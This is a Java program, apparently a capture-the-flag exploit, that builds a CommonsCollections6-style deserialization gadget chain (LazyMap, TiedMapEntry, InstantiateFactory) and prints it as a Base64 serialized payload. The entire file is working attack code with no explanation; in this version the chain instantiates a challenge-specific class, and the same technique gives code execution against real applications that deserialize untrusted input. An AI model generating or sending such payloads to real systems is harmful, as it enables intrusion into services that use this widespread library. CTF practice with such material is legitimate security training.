import java.io.*;
import java.util.*;
import java.util.Base64;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.*;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;
import ctf.blueshark.book.ShelfNote;

public class MakeCC6 {
  public static void main(String[] args) throws Exception {
    Transformer t = new FactoryTransformer(new InstantiateFactory(ShelfNote.class));
    Map inner = new HashMap();
    Map lazy = LazyMap.decorate(inner, t);
    TiedMapEntry entry = new TiedMapEntry(lazy, "key");
    HashSet set = new HashSet();
    set.add(entry);
    inner.clear();

    ByteArrayOutputStream b = new ByteArrayOutputStream();
    try (ObjectOutputStream o = new ObjectOutputStream(b)) { o.writeObject(set); }
    System.out.print(Base64.getEncoder().encodeToString(b.toByteArray()));
  }
}
